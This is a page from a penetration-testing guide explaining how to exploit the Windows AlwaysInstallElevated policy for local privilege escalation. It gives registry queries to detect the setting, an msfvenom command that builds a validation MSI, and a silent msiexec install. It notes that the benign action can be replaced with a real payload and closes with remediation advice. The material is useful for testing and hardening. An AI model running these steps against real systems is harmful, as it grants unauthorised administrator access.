---
description: Detect and exploit AlwaysInstallElevated MSI misconfiguration for Windows local privilege escalation.
icon: box-open
tags:
  - alwaysinstallelevated
  - windows-privilege-escalation
  - msi-abuse
layout:
  tags:
    visible: false
---

# AlwaysInstallElevated Windows Privilege Escalation

`AlwaysInstallElevated` is a dangerous Windows policy that allows a non-administrator user to install MSI packages with elevated privileges when both the current-user and local-machine registry keys are enabled.

## Detection

The finding is exploitable when both values return `1`:

```cmd
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

<figure><img src="../../.gitbook/assets/image (2332).png" alt="AlwaysInstallElevated registry keys enabled"><figcaption></figcaption></figure>

## Lab Validation

In a controlled lab, create an MSI that performs a clearly visible validation action, such as writing the elevated identity to a temporary file. Replace the action with the authorized payload only after confirming scope and listener setup.

```bash
msfvenom -p windows/exec CMD='cmd /c whoami > C:\Windows\Temp\msi-check.txt' -f msi -o check.msi
```

<figure><img src="../../.gitbook/assets/image (2333).png" alt="MSI payload transferred to the Windows target"><figcaption></figcaption></figure>

## Execute the Installer

Install the MSI silently:

```cmd
msiexec /quiet /qn /i check.msi
type C:\Windows\Temp\msi-check.txt
```

<figure><img src="../../.gitbook/assets/image (2334).png" alt="Elevated shell received after MSI execution"><figcaption></figcaption></figure>

## Key Points

* Both registry keys must be enabled.
* The MSI runs with elevated privileges.
* If only one key is enabled, keep it as a hardening finding but do not treat it as a working privesc.
* Remediate by disabling the policy and monitoring abnormal MSI installations.
